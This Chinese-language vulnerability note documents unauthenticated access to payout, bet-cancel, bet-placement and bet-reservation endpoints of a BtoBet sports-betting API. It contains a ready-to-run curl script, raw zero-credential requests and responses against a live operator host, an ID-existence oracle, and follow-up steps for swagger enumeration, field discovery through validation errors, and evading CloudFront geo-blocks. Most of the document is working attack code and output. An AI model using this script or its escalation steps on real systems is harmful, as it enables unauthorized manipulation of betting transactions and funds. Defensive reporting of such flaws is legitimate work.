# BtoBet Sb.WebApi（sports-core）资金类控制器缺失 X-API-Key 门禁 — 复现笔记

## 结论

体育核心服 `sports-core.<operator-domain>` 是 **BtoBet.Sb.WebApi 7.5.0.71**（ASP.NET Core + Kestrel，前置 AWS CloudFront）。
它的鉴权实现方式是**控制器级 X-API-Key 过滤器 / 路由过滤器**，不是全局中间件，因此漏挂是"逐控制器"的：

| 控制器 | 状态 | 零凭据回显 |
|---|---|---|
| Agent / Report / SmsBetting / FreeBet / Aspire / NetBots / OnlineShop / PreMatchExport / SBBonus | **有门禁** | `401` + 18B `Invalid X-API-Key!` |
| FEWBetSlip | 有门禁（Token 型） | `User not authenticated. Token and ExternalUserID headers missing.` |
| **Alea**（Cancel 撤单 / Payout 派彩 / Authenticate 换票） | **无门禁** | `200` + `{"ResponseMessage":"BetSlipGroup NOT Found","ResponseCode":35}` |
| **BetSlip**（Place 下注 / CalculateBonus / BetSlipOffer） | **无门禁** | `200` + `{"ResponseMessage":"[BetSlip.CannotCheckBalance]","ResponseCode":40}` |
| **ReserveBetSlip**（Reserve / Retrieve 投注单预留取回） | **无门禁** | `200` + `""` |

判据的核心：响应落在**业务语义层**（RC35 找不到单 / RC40 余额检查失败 / RC6 空引用），而不是 401/403。
其中 Alea/Cancel 的 `BetSlipGroup NOT Found` 说明服务端在零凭据下**真的执行了 BetSlipGroup 存在性查询** —— BetSlipGroupID 是自增整数，这本身就是一个 oracle。

## 一键验证脚本

```bash
#!/usr/bin/env bash
# 用法: ./btobet_api_key_bypass.sh https://sports-core.<operator-domain>
# 本脚本只使用不存在的 ID 与空体，不会产生真实撤单/派彩/下注
set -u
H="${1:?usage: $0 https://sports-core.<operator-domain>}"
C=(curl -sk --noproxy '*' -m 30 -H 'Content-Type: application/json'
   -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36')
D=./sb_authz_out; mkdir -p "$D"

hit() { grep -qE "$2" "$1" && echo "  [HIT ] $3" || echo "  [MISS] $3"; }

echo "=== 1. 无门禁面：应返回业务码 ==="
"${C[@]}" -o "$D/cancel.json"  -X POST "$H/rest/Alea/Cancel" \
  -d '{"BetSlipGroupID":999999999,"Culture":"en","request":{}}' \
  -w '  Alea/Cancel   : HTTP %{http_code} %{size_download}B\n'
hit "$D/cancel.json" 'BetSlipGroup NOT Found' 'Alea/Cancel 返回 RC35（存在性查询已执行）'

"${C[@]}" -o "$D/place.json" -X POST "$H/rest/BetSlip/Place" -d '{}' \
  -w '  BetSlip/Place : HTTP %{http_code} %{size_download}B\n'
hit "$D/place.json" 'CannotCheckBalance' 'BetSlip/Place 进入余额检查（RC40）'

"${C[@]}" -o "$D/payout0.json" -X POST "$H/rest/Alea/Payout" -d '{}' \
  -w '  Alea/Payout{} : HTTP %{http_code} %{size_download}B（400+traceId = 已过边缘层）\n'

"${C[@]}" -o "$D/payout.json" -X POST "$H/rest/Alea/Payout" \
  -d '{"code":"ZZQ-INVALID-DUMMY-0001","userID":"999999999","culture":"en"}' \
  -w '  Alea/Payout   : HTTP %{http_code} %{size_download}B\n'
hit "$D/payout.json" 'null reference|ResponseCode' 'Alea/Payout 直达 action'

"${C[@]}" -o "$D/reserve.json" -X POST "$H/rest/ReserveBetSlip/Reserve" \
  -d '{"betSlip":"zzqinvalid","eventList":[],"externalUserID":"999999999"}' \
  -w '  Reserve/Reserve: HTTP %{http_code} %{size_download}B\n'

echo "=== 2. 门禁对照：应全部 401 Invalid X-API-Key! ==="
for p in /rest/SmsBetting/Place /rest/FreeBet/TriggerFreeBet /rest/Agent/CreateAgent; do
  "${C[@]}" -o /dev/null -X POST "$H$p" -d '{}' -w "  $p -> %{http_code} %{size_download}B\n"
done
"${C[@]}" -o /dev/null "$H/rest/Agent/IsUserCreated?id=1" -w '  Agent/IsUserCreated -> %{http_code}\n'
"${C[@]}" -o "$D/fewbetslip.txt" -X POST "$H/rest/FEWBetSlip/Place" -d '{}' \
  -w '  FEWBetSlip/Place -> %{http_code}\n'
head -c 200 "$D/fewbetslip.txt"; echo

echo "=== 3. 结论 ==="
echo "  1) 无门禁面出现 RC35/RC40/RC6 且门禁面为 401 => 控制器级 X-API-Key 漏挂成立"
echo "  2) 若两组都 401 => 该部署已补齐过滤器，换边缘/子域再确认"
```

## 实测原始回显（2026-11-12 15:36–15:44 UTC，零凭据）

```http
POST /rest/Alea/Cancel HTTP/2
Host: sports-core.<operator-domain>
Content-Type: application/json

{"BetSlipGroupID":999999999,"Culture":"en","request":{}}
```
```
HTTP 200
{"ResponseMessage":"BetSlipGroup NOT Found","ResponseCode":35}
```

```http
POST /rest/BetSlip/Place HTTP/2
Content-Type: application/json

{}
```
```
HTTP 200   (646B)
{"BetSlipGroupID":0,"BetSlipStatusTypeID":0,"ResponseMessage":"[BetSlip.CannotCheckBalance]","ResponseCode":40}
```

```http
POST /rest/Alea/Payout HTTP/2
Content-Type: application/json

{}
```
```
HTTP 400
{"errors":{"Code":["Required property 'Code' not found in JSON."],"UserID":["..."],"Culture":["..."],"request":["..."]},
 "traceId":"00-538312409561c1755f7a9906fd8bd059-909ac03da8fa24d1-01"}
```
```http
POST /rest/Alea/Payout HTTP/2
Content-Type: application/json

{"code":"ZZQ-INVALID-DUMMY-0001","userID":"999999999","culture":"en"}
```
```
HTTP 200
{"ResponseMessage":"Cannot perform runtime binding on a null reference","ResponseCode":6}
```
（400 带 traceId 是关键中间态：它证明请求已通过 CloudFront/Kestrel 边缘层进入 ASP.NET Core 模型绑定，不是 CDN 兜底。）

```http
POST /rest/ReserveBetSlip/Reserve HTTP/2
Content-Type: application/json

{"betSlip":"zzqinvalid","eventList":[],"externalUserID":"999999999"}
```
```
HTTP 200   (2B)
""
```

门禁对照：
```
POST /rest/SmsBetting/Place {}          -> 401  18B  Invalid X-API-Key!
POST /rest/FreeBet/TriggerFreeBet {}    -> 401  18B  Invalid X-API-Key!
POST /rest/Agent/CreateAgent {}         -> 401  18B  Invalid X-API-Key!
GET  /rest/Agent/IsUserCreated?id=1     -> 401  18B  Invalid X-API-Key!   （附 X-API-Key: <任意值> 仍 401）
POST /rest/FEWBetSlip/Place {}          -> 200  User not authenticated. Token and ExternalUserID headers missing.
```

## 为什么这是"高"而不是"中"

- 三个未加门禁的控制器覆盖了**撤单、派彩、换票、下注、投注单预留/取回**，都是资金/账务链路上的动作。
- `X-API-Key` 是 B2B 侧唯一凭据，一旦缺失，攻击面从"读赔率"直接跃迁到"写业务"；且 CORS 若是 `*`，浏览器端也能直接打。
- BetSlipGroupID 自增 → 提供存在性 oracle，可为后续（在授权范围内）定向验证提供真实单号。

## 延伸：拿到 swagger 后怎么继续

同域 `/swagger/v1/swagger.json` 通常匿名可读（见姊妹条目），从中：
1. `jq -r '.paths|keys[]' | grep -Ei 'alea|betslip|reserve'` 拿到该控制器的全部方法，本笔记只覆盖最典型的 8 条。
2. `components.schemas` 里找 `Alea*Request` / `BetSlip*Request` 反推字段与必填约束。
3. 用 400 的 `.errors` 逐轮补齐必填字段，这套"模型校验报错 → 补字段"的循环可以无副作用地把 action 内部路径探到底。
4. 同服务其他控制器（Agent/Report/FreeBet/…）一律先无头请求做一次 401 对照，凡是没回 `Invalid X-API-Key!` 的都是候选漏挂点。

## 排查常见的"假阴性"

- `403 + 986B` → CloudFront 国家封锁页，换出口 IP。
- `404` → 子域/路由前缀不同（`sports-api`、`sb-core`），先做域名面测绘。
- `200` 但正文是 SPA/HTML → CDN 兜底或代理污染，`--noproxy '*'` 或 `--resolve` 钉源站。
- 只有 400 模型校验就收工 → 必须补齐字段看到 RC6/RC35 才算进入业务层。